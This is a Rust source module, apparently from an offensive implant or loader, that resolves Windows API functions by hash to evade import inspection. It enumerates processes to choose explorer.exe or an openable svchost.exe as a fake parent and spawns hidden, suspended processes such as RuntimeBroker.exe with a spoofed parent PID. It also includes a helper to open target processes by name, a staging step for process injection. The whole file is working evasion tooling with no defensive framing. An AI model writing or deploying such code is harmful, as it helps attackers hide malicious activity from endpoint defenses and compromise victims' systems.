use core::ffi::c_void;
use super::api_resolve;

const KERNEL32_HASH: u32 = api_resolve::djb2(b"kernel32.dll");
const KERNELBASE_HASH: u32 = api_resolve::djb2(b"kernelbase.dll");

const INIT_ATTR_LIST_HASH: u32 = api_resolve::djb2(b"InitializeProcThreadAttributeList");
const UPDATE_ATTR_HASH: u32 = api_resolve::djb2(b"UpdateProcThreadAttribute");
const DELETE_ATTR_LIST_HASH: u32 = api_resolve::djb2(b"DeleteProcThreadAttributeList");
const CREATE_PROCESS_W_HASH: u32 = api_resolve::djb2(b"CreateProcessW");
const CLOSE_HANDLE_HASH: u32 = api_resolve::djb2(b"CloseHandle");
const OPEN_PROCESS_HASH: u32 = api_resolve::djb2(b"OpenProcess");
const CREATE_TOOLHELP_HASH: u32 = api_resolve::djb2(b"CreateToolhelp32Snapshot");
const PROCESS32_FIRST_HASH: u32 = api_resolve::djb2(b"Process32FirstW");
const PROCESS32_NEXT_HASH: u32 = api_resolve::djb2(b"Process32NextW");

const PROC_THREAD_ATTRIBUTE_PARENT_PROCESS: usize = 0x00020000;
const PROCESS_CREATE_PROCESS: u32 = 0x0080;
const EXTENDED_STARTUPINFO_PRESENT: u32 = 0x00080000;
const CREATE_SUSPENDED: u32 = 0x00000004;
const CREATE_NO_WINDOW: u32 = 0x08000000;
const TH32CS_SNAPPROCESS: u32 = 0x00000002;

type FnInitAttrList = unsafe extern "system" fn(
    *mut u8, u32, u32, *mut usize,
) -> i32;
type FnUpdateAttr = unsafe extern "system" fn(
    *mut u8, u32, usize, *mut c_void, usize, *mut c_void, *mut usize,
) -> i32;
type FnDeleteAttrList = unsafe extern "system" fn(*mut u8) -> ();
type FnCreateProcessW = unsafe extern "system" fn(
    *const u16, *mut u16, *mut c_void, *mut c_void,
    i32, u32, *mut c_void, *const u16,
    *mut StartupInfoExW, *mut ProcessInformation,
) -> i32;
type FnCloseHandle = unsafe extern "system" fn(isize) -> i32;
type FnOpenProcess = unsafe extern "system" fn(u32, i32, u32) -> isize;
type FnCreateToolhelp = unsafe extern "system" fn(u32, u32) -> isize;
type FnProcess32FirstW = unsafe extern "system" fn(isize, *mut ProcessEntry32W) -> i32;
type FnProcess32NextW = unsafe extern "system" fn(isize, *mut ProcessEntry32W) -> i32;

#[repr(C)]
struct StartupInfoW {
    cb: u32,
    _reserved: *mut u16,
    _desktop: *mut u16,
    _title: *mut u16,
    _dw_x: u32,
    _dw_y: u32,
    _dw_x_size: u32,
    _dw_y_size: u32,
    _dw_x_count_chars: u32,
    _dw_y_count_chars: u32,
    _dw_fill_attribute: u32,
    dw_flags: u32,
    w_show_window: u16,
    _cb_reserved2: u16,
    _lp_reserved2: *mut u8,
    _h_std_input: isize,
    _h_std_output: isize,
    _h_std_error: isize,
}

#[repr(C)]
struct StartupInfoExW {
    startup_info: StartupInfoW,
    lp_attribute_list: *mut u8,
}

#[repr(C)]
struct ProcessInformation {
    h_process: isize,
    h_thread: isize,
    dw_process_id: u32,
    dw_thread_id: u32,
}

#[repr(C)]
struct ProcessEntry32W {
    dw_size: u32,
    _cnt_usage: u32,
    th32_process_id: u32,
    _th32_default_heap_id: usize,
    _th32_module_id: u32,
    _cnt_threads: u32,
    th32_parent_process_id: u32,
    _pc_pri_class_base: i32,
    _dw_flags: u32,
    sz_exe_file: [u16; 260],
}

// Target parent process names (preferred → fallback)
const EXPLORER: [u16; 13] = [
    0x65, 0x78, 0x70, 0x6C, 0x6F, 0x72, 0x65, 0x72,
    0x2E, 0x65, 0x78, 0x65, 0x00, // explorer.exe
];
const SVCHOST: [u16; 12] = [
    0x73, 0x76, 0x63, 0x68, 0x6F, 0x73, 0x74,
    0x2E, 0x65, 0x78, 0x65, 0x00, // svchost.exe
];

fn wide_lower(c: u16) -> u16 {
    if c >= b'A' as u16 && c <= b'Z' as u16 { c + 32 } else { c }
}

fn wide_eq(a: &[u16], b: &[u16]) -> bool {
    for (x, y) in a.iter().zip(b.iter()) {
        if *x == 0 && *y == 0 { return true; }
        if wide_lower(*x) != wide_lower(*y) { return false; }
        if *x == 0 || *y == 0 { return false; }
    }
    true
}

/// Find a suitable parent PID.
/// Tries explorer.exe first, then iterates svchost.exe instances
/// (many are PPL on Server 2022, so we collect all and try OpenProcess).
unsafe fn find_parent_pid(
    create_snap: FnCreateToolhelp,
    proc_first: FnProcess32FirstW,
    proc_next: FnProcess32NextW,
    close: FnCloseHandle,
    open_proc: FnOpenProcess,
) -> Option<u32> {
    let snap = create_snap(TH32CS_SNAPPROCESS, 0);
    if snap == -1 || snap == 0 { return None; }

    let mut entry: ProcessEntry32W = core::mem::zeroed();
    entry.dw_size = core::mem::size_of::<ProcessEntry32W>() as u32;

    let mut explorer_pid: Option<u32> = None;
    let mut svchost_pids: alloc::vec::Vec<u32> = alloc::vec::Vec::new();

    if proc_first(snap, &mut entry) != 0 {
        loop {
            if explorer_pid.is_none() && wide_eq(&entry.sz_exe_file, &EXPLORER) {
                explorer_pid = Some(entry.th32_process_id);
            }
            if wide_eq(&entry.sz_exe_file, &SVCHOST) {
                svchost_pids.push(entry.th32_process_id);
            }
            if explorer_pid.is_some() && svchost_pids.len() >= 10 { break; }

            entry.dw_size = core::mem::size_of::<ProcessEntry32W>() as u32;
            if proc_next(snap, &mut entry) == 0 { break; }
        }
    }
    close(snap);

    // Prefer explorer if running (workstation with desktop session)
    if let Some(pid) = explorer_pid {
        let h = open_proc(PROCESS_CREATE_PROCESS, 0, pid);
        if h != 0 && h != -1 {
            close(h);
            return Some(pid);
        }
    }

    // Try each svchost — skip PPL ones we can't open
    for pid in svchost_pids {
        let h = open_proc(PROCESS_CREATE_PROCESS, 0, pid);
        if h != 0 && h != -1 {
            close(h);
            return Some(pid);
        }
    }

    None
}

/// Spawn a suspended, hidden process with a spoofed parent PID.
/// Returns (process_handle, thread_handle, pid) on success.
pub fn spawn_with_spoofed_ppid(spawn_path: &str) -> Option<(isize, isize, u32)> {
    unsafe {
        let k32 = api_resolve::get_module_by_hash(KERNEL32_HASH)?;
        // Resolve proc thread attr functions from kernelbase (avoid forwarding issues)
        let kb = api_resolve::get_module_by_hash(KERNELBASE_HASH).unwrap_or(k32);

        let init_attr: FnInitAttrList = core::mem::transmute(
            api_resolve::get_export_by_hash(kb, INIT_ATTR_LIST_HASH)
                .or_else(|| api_resolve::get_export_by_hash(k32, INIT_ATTR_LIST_HASH))?
        );
        let update_attr: FnUpdateAttr = core::mem::transmute(
            api_resolve::get_export_by_hash(kb, UPDATE_ATTR_HASH)
                .or_else(|| api_resolve::get_export_by_hash(k32, UPDATE_ATTR_HASH))?
        );
        let delete_attr: FnDeleteAttrList = core::mem::transmute(
            api_resolve::get_export_by_hash(kb, DELETE_ATTR_LIST_HASH)
                .or_else(|| api_resolve::get_export_by_hash(k32, DELETE_ATTR_LIST_HASH))?
        );
        let create_proc: FnCreateProcessW = core::mem::transmute(api_resolve::get_export_by_hash(k32, CREATE_PROCESS_W_HASH)?);
        let close: FnCloseHandle = core::mem::transmute(api_resolve::get_export_by_hash(k32, CLOSE_HANDLE_HASH)?);
        let open_proc: FnOpenProcess = core::mem::transmute(api_resolve::get_export_by_hash(k32, OPEN_PROCESS_HASH)?);
        let create_snap: FnCreateToolhelp = core::mem::transmute(api_resolve::get_export_by_hash(k32, CREATE_TOOLHELP_HASH)?);
        let proc_first: FnProcess32FirstW = core::mem::transmute(api_resolve::get_export_by_hash(k32, PROCESS32_FIRST_HASH)?);
        let proc_next: FnProcess32NextW = core::mem::transmute(api_resolve::get_export_by_hash(k32, PROCESS32_NEXT_HASH)?);

        let parent_pid = find_parent_pid(create_snap, proc_first, proc_next, close, open_proc)?;

        let parent_handle = open_proc(PROCESS_CREATE_PROCESS, 0, parent_pid);
        if parent_handle == 0 || parent_handle == -1 {
            return None;
        }

        // Get attribute list size
        let mut attr_size: usize = 0;
        init_attr(core::ptr::null_mut(), 1, 0, &mut attr_size);
        if attr_size == 0 {
            close(parent_handle);
            return None;
        }

        let mut attr_buf: Vec<u8> = vec![0u8; attr_size];
        let attr_list = attr_buf.as_mut_ptr();

        if init_attr(attr_list, 1, 0, &mut attr_size) == 0 {
            close(parent_handle);
            return None;
        }

        let mut parent_handle_val = parent_handle;

        if update_attr(
            attr_list,
            0,
            PROC_THREAD_ATTRIBUTE_PARENT_PROCESS,
            &mut parent_handle_val as *mut isize as *mut c_void,
            core::mem::size_of::<isize>(),
            core::ptr::null_mut(),
            core::ptr::null_mut(),
        ) == 0 {
            delete_attr(attr_list);
            close(parent_handle);
            return None;
        }

        let mut cmd_line: alloc::vec::Vec<u16> = if spawn_path.is_empty() {
            let default_target = "C:\\Windows\\System32\\RuntimeBroker.exe\0";
            default_target.encode_utf16().collect()
        } else {
            let mut v: alloc::vec::Vec<u16> = spawn_path.encode_utf16().collect();
            v.push(0);
            v
        };

        let mut si_ex: StartupInfoExW = core::mem::zeroed();
        si_ex.startup_info.cb = core::mem::size_of::<StartupInfoExW>() as u32;
        si_ex.startup_info.dw_flags = 0x00000001; // STARTF_USESHOWWINDOW
        si_ex.startup_info.w_show_window = 0; // SW_HIDE
        si_ex.lp_attribute_list = attr_list;

        let mut pi: ProcessInformation = core::mem::zeroed();

        let flags = CREATE_SUSPENDED | CREATE_NO_WINDOW | EXTENDED_STARTUPINFO_PRESENT;

        let ret = create_proc(
            core::ptr::null(),
            cmd_line.as_mut_ptr(),
            core::ptr::null_mut(),
            core::ptr::null_mut(),
            0,
            flags,
            core::ptr::null_mut(),
            core::ptr::null(),
            &mut si_ex,
            &mut pi,
        );

        delete_attr(attr_list);
        drop(attr_buf);
        close(parent_handle);

        if ret == 0 {
            return None;
        }

        Some((pi.h_process, pi.h_thread, pi.dw_process_id))
    }
}

/// Find an already-running process by name and open it with the given access mask.
/// Tries each name in priority order; for each name, tries all matching PIDs.
/// Returns the opened process handle on success.
pub fn find_and_open_process(target_names: &[&[u16]], access_mask: u32) -> Option<isize> {
    unsafe {
        let k32 = api_resolve::get_module_by_hash(KERNEL32_HASH)?;
        let create_snap: FnCreateToolhelp = core::mem::transmute(
            api_resolve::get_export_by_hash(k32, CREATE_TOOLHELP_HASH)?
        );
        let proc_first: FnProcess32FirstW = core::mem::transmute(
            api_resolve::get_export_by_hash(k32, PROCESS32_FIRST_HASH)?
        );
        let proc_next: FnProcess32NextW = core::mem::transmute(
            api_resolve::get_export_by_hash(k32, PROCESS32_NEXT_HASH)?
        );
        let close: FnCloseHandle = core::mem::transmute(
            api_resolve::get_export_by_hash(k32, CLOSE_HANDLE_HASH)?
        );
        let open_proc: FnOpenProcess = core::mem::transmute(
            api_resolve::get_export_by_hash(k32, OPEN_PROCESS_HASH)?
        );

        let snap = create_snap(TH32CS_SNAPPROCESS, 0);
        if snap == -1 || snap == 0 { return None; }

        let mut entry: ProcessEntry32W = core::mem::zeroed();
        entry.dw_size = core::mem::size_of::<ProcessEntry32W>() as u32;

        let mut candidates: alloc::vec::Vec<(usize, u32)> = alloc::vec::Vec::new();

        if proc_first(snap, &mut entry) != 0 {
            loop {
                let pid = entry.th32_process_id;
                if pid > 4 {
                    for (idx, name) in target_names.iter().enumerate() {
                        if wide_eq(&entry.sz_exe_file, name) {
                            candidates.push((idx, pid));
                            break;
                        }
                    }
                }
                entry.dw_size = core::mem::size_of::<ProcessEntry32W>() as u32;
                if proc_next(snap, &mut entry) == 0 { break; }
            }
        }
        close(snap);

        candidates.sort_by_key(|c| c.0);

        for (_, pid) in candidates {
            let h = open_proc(access_mask, 0, pid);
            if h != 0 && h != -1 {
                return Some(h);
            }
        }

        None
    }
}

/// Spawn a plain suspended process without PPID spoofing (fallback).
pub fn spawn_plain_suspended(spawn_path: &str) -> Option<(isize, isize, u32)> {
    unsafe {
        let k32 = api_resolve::get_module_by_hash(KERNEL32_HASH)?;
        let create_proc: FnCreateProcessW = core::mem::transmute(
            api_resolve::get_export_by_hash(k32, CREATE_PROCESS_W_HASH)?
        );

        let mut cmd_line: alloc::vec::Vec<u16> = if spawn_path.is_empty() {
            "C:\\Windows\\System32\\dllhost.exe\0".encode_utf16().collect()
        } else {
            let mut v: alloc::vec::Vec<u16> = spawn_path.encode_utf16().collect();
            v.push(0);
            v
        };

        let mut si_ex: StartupInfoExW = core::mem::zeroed();
        si_ex.startup_info.cb = core::mem::size_of::<StartupInfoExW>() as u32;
        si_ex.startup_info.dw_flags = 0x00000001;
        si_ex.startup_info.w_show_window = 0;

        let mut pi: ProcessInformation = core::mem::zeroed();

        let ret = create_proc(
            core::ptr::null(),
            cmd_line.as_mut_ptr(),
            core::ptr::null_mut(),
            core::ptr::null_mut(),
            0,
            CREATE_SUSPENDED | CREATE_NO_WINDOW,
            core::ptr::null_mut(),
            core::ptr::null(),
            &mut si_ex,
            &mut pi,
        );

        if ret == 0 {
            return None;
        }
        Some((pi.h_process, pi.h_thread, pi.dw_process_id))
    }
}
